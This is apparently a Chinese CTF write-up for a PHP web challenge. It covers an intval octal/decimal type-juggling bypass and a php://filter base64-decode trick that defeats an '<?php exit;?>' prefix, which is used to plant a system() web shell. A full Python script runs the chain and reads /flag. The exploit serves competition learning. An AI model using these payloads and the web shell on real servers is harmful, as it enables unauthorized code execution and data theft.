---
title: "ezphp｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Web / Week1，ezphp 解题记录。"
description: "第十七届极客大挑战 · Web / Week1"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Web", "极客大挑战"]
competition: "geek-17"
competition_order: 21
challenge: "ezphp"
discipline: "Web"
week: "Week1"
ShowToc: true
ShowPostNavLinks: true
---

这题我没学过 php，纯靠查

进去后是一段代码，主要看这段：

```python
if (intval($num, 0) === 411413) {
    $_SESSION['ezphp_level1'] = true;
    header("Location: death.php");
    exit;
}
```

所以网址后面加一个/?num=%2001443425就OK

`intval` 第二个参数传 0 表示自动识别进制。411413 的八进制是 1443425，写成 `01443425` 就能被认出来但上面还有个 `!strpos($num, "0")`：要求字符串里有 "0"，且不能在第一位,八进制又必须 0 开头，解法是在前面垫一个空格，`" 01443425"`：

- `strpos` 找 "0" 返回 1，过
- `intval` 跳过空白，看到 0 前缀按八进制算，结果 411413，严格相等
- 而 `$num == 411413` 那一步，PHP 把这个字符串按十进制读成 1443425，不等于 411413，所以不 die

同一个字符串，两个函数读出两个数。地址加/?num=%2001443425，%20 是空格。

来到了这里：

```python
<?php
session_start();

if (empty($_SESSION['ezphp_level1'])) {
    http_response_code(404);
    exit("not found");
}

highlight_file(__FILE__);

if (!isset($_GET['filename'], $_POST['content'])) {
    exit;
}

$filename = $_GET['filename'];
$content = $_POST['content'];

if (!is_string($filename) || !is_string($content)) {
    exit("说了xiexie不喜欢数组。");
}

// hint：普通相对路径会写入站点根目录 /var/www/html/。
$written = @file_put_contents(
    $filename,
    "<?php exit;?>" . $content
);

if ($written === false) {
    exit("写入失败。");
}

echo "xiexie吞了吞口水，他好像知道自己失败了";
?>
```

death.php 把 filename 走 GET、content 走 POST，写进去的内容前面固定拼了 。直接写 shell 会被 exit 干掉。注释里提示相对路径落到 /var/www/html/，说明文件名可以随便指定，问题只是怎么把前缀处理掉

用 php://filter，convert.base64-decode 会把不是 base64 的字符直接丢掉， 过滤完只剩 phpexit 七个字母，补一个 A 凑成 8 个字符，正好两组，解出 6 字节乱码而这 6 个字节落在 &lt;?php 前面，PHP 只当普通文本输出，不影响后面执行，从第 9 个字符开始按 4 字符一组对齐，解出来就是自己的 shell

它的 base64 是 PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==，前面拼上那个 A：

```python
filename=php://filter/write=convert.base64-decode/resource=shell.php
content=APD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==
```

访问 shell.php?0=cat%20/flag，%20 是空格，前面会带几个乱码字节，后面就是 flag，先请求第一关拿 PHPSESSID

脚本：

```python
import urllib.request, urllib.parse, http.cookiejar

u = "http://80-ac91d8a3-00c9-40cc-8fb7-fc8edd510be4.challenge.ctfplus.cn"
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

op.open(u + "/?num=%2001443425")

body = urllib.parse.urlencode({"content": "APD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg=="}).encode()
op.open(urllib.request.Request(u + "/death.php?filename=" + urllib.parse.quote("php://filter/write=convert.base64-decode/resource=shell.php", safe=""), data=body))

print(op.open(u + "/shell.php?0=cat%20/flag").read().decode(errors="replace"))

input()
```

flag：SYC{Y0u_have_alr3ady_g0tten_started_w1th_PHP}

以上
